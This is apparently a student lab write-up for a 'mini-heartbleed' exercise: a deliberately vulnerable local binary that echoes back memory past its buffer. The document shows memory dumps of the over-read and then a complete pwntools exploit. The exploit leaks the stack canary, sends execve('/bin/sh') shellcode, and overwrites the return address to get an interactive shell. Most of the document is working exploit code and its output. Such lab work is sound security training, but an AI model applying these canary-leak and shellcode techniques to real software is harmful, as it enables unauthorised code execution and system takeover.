## Description
The 'server' will read the length from the user, and do an unsafe copy of their input into a buffer. It then uses the user-supplied length to read back values from memory, which it sends back to the user.
```
[01] Ping server with a payload:
  len? 10
  payload? aaaaaaaaaa
Response:
> 0000: 61 61 61 61 61 61 61 61 61 61
```
However, if we provide a longer value than the buffer length, it will read whatever is there: 
```
[02] Ping server with a payload:
  len? 516 
  payload? 
Response:
> 0000: 0A 61 61 61 61 61 61 61 61 61 04 08 00 00 00 00 
> 0010: E8 CF FF F7 FF B5 F0 00 E8 CF FF F7 00 00 00 00 
> 0020: 00 14 FC F7 BC 3C D8 F7 20 09 D8 F7 24 6F 37 8C 
> 0030: 19 30 FD F7 01 00 00 00 01 00 00 00 CC 44 D8 F7 
> 0040: 81 00 00 00 3C 13 D9 F7 00 14 FC F7 68 D2 FF FF 
> 0050: 64 D2 FF FF 70 D2 FF FF 6C D2 FF FF 78 D2 FF FF 
> 0060: 03 00 00 00 00 00 00 00 BC 3C D8 F7 E8 CF FF F7 
> 0070: 3C 13 D9 F7 00 83 04 08 64 D2 FF FF 24 6F 37 8C 
> 0080: 79 BB 61 04 04 00 00 00 F4 D2 FF FF 68 D2 FF FF 
> 0090: F0 16 FC F7 70 D2 FF FF F0 16 FC F7 78 D2 FF FF 
> 00A0: F0 16 FC F7 93 83 04 08 00 00 00 00 00 00 00 00 
> 00B0: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 
> 00C0: 24 6F 37 8C F4 DB FF F7 F4 D2 FF FF F8 D2 FF FF 
> 00D0: DE 37 FD F7 A0 82 04 08 F8 D2 FF FF 8C DB FF F7 
> 00E0: 01 00 00 00 30 17 FC F7 01 00 00 00 00 00 00 00 
> 00F0: 01 00 00 00 20 DA FF F7 01 00 00 00 20 DA FF F7 
> 0100: 01 00 00 00 20 DA FF F7 00 00 00 00 E8 CF FF F7 
> 0110: 18 00 00 00 00 00 00 00 18 00 00 00 00 00 00 00 
> 0120: 18 00 00 00 00 00 00 00 2E 4E 3D F6 71 EA B1 07 
> 0130: 0E 00 00 00 A0 D3 FF FF 14 D3 FF FF FF FF FF FF 
> 0140: CC 44 D8 F7 00 14 FC F7 8C FB D8 F7 00 14 FC F7 
> 0150: 8C 10 D9 F7 00 14 FC F7 00 00 00 00 34 AE FA F7 
> 0160: 40 BD FA F7 00 00 00 00 B6 F9 DF F7 40 BD FA F7 
> 0170: C6 8A FD F7 00 83 04 08 20 DA FF F7 74 D3 FF FF 
> 0180: F4 DB FF F7 7D F9 DF F7 34 AE FA F7 40 BD FA F7 
> 0190: 34 AE FA F7 AC D3 FF FF 96 CE DF F7 40 BD FA F7 
> 01A0: 00 00 00 00 00 00 00 00 F0 82 04 08 7B CE DF F7 
> 01B0: A8 A7 FA F7 40 BD FA F7 20 2B DF F7 40 BD FA F7 
> 01C0: 00 00 00 00 00 00 00 00 34 AE FA F7 BC 0B 00 00 
> 01D0: BC 0B 00 00 8C D4 FF FF 00 00 00 00 C8 D3 FF FF 
> 01E0: B0 AB FD F7 00 00 00 00 BC 0B 00 00 8C D4 FF FF 
> 01F0: 60 CB FF F7 C8 D3 FF FF 59 93 04 08 40 BD FA F7 
> 0200: 00 30 5D C3
```
The last 4 bytes is the canary, since there are no other local variables. We have the opportunity to make two requests, so we can leak the canary in the first one, and then use it in our exploit during the second request. 
```
[+] Starting local process '/home/lab04/mini-heartbleed/target': pid 2803
we leaked the canary, it's: 0xb90b2000
launching stage 2 >:)
[*] Switching to interactive mode
[02] Ping server with a payload:
  len?   payload? Response:
> 0000: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 0010: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 0020: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 0030: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 0040: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 0050: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 0060: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 0070: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 0080: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 0090: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 00A0: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 00B0: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 00C0: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 00D0: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 00E0: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 00F0: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 0100: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 0110: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 0120: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 0130: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 0140: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 0150: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 0160: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 0170: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 0180: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 0190: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 01A0: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 01B0: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 01C0: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 01D0: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 01E0: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 01F0: 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 41 
> 0200: 00 20 0B B9 EF BE AD DE A5 DF FF FF 
```
 
## Exploit

```
#!/usr/bin/env python3
from pwn import * 
import sys
context.update(arch='i386', os='linux')
TARGET = '/home/lab04/mini-heartbleed/target'


payload = 0x1ff*b"A" # fill the buffer

pad = b'\x90'*32
shellcode = asm('''
/* execve(path='/bin///sh', argv=['sh'], envp=0) */
/* push '/bin///sh\x00' */
push 0x68
push 0x732f2f2f
push 0x6e69622f
mov ebx, esp
/* push argument array ['sh\x00'] */
/* push 'sh\x00\x00' */
push 0x1010101
xor dword ptr [esp], 0x1016972
xor ecx, ecx
push ecx /* null terminate */
push 4
pop ecx
add ecx, esp
push ecx /* 'sh\x00' */
mov ecx, esp
xor edx, edx
/* call execve() */
push 0x4b /* 0xb */
pop eax
xor eax, 0x40
int 0x80
''') 
arguments = [pad + shellcode]
argv = [TARGET] + arguments

# gdb script
gdbscript = '''
init-pwndbg
b *main
c
b *start+97
c
'''

if '-d' in sys.argv: 
    p = gdb.debug(argv, env={}, gdbscript=gdbscript)
else: 
    p = process(argv, env={})

# send the payload here
p.sendline(b'516') # read more than just the buffer to leak the canary
p.sendline(payload)
output = p.recvuntil(b'> 0200:')
output += p.recvline()  # Get the final line


leaked = output.split(b"\n")[-2]
canary_pieces = [int(b.decode(), 16) for b in leaked.split(b':')[1].strip().split(b' ')]
canary = 0
for i, byte in enumerate(canary_pieces): 
    canary ^= byte << 8*i

print(f"we leaked the canary, it's: {hex(canary)}")
print(f"launching stage 2 >:)")

ebp = 0xdeadbeef
ra = 0xffffdfa5 # return address overwrite with our shellcode location in argv[1]

p.sendline(b'524')
p.sendline(b'A'*0x200 + p32(canary) + p32(ebp) + p32(ra))
p.interactive()
```
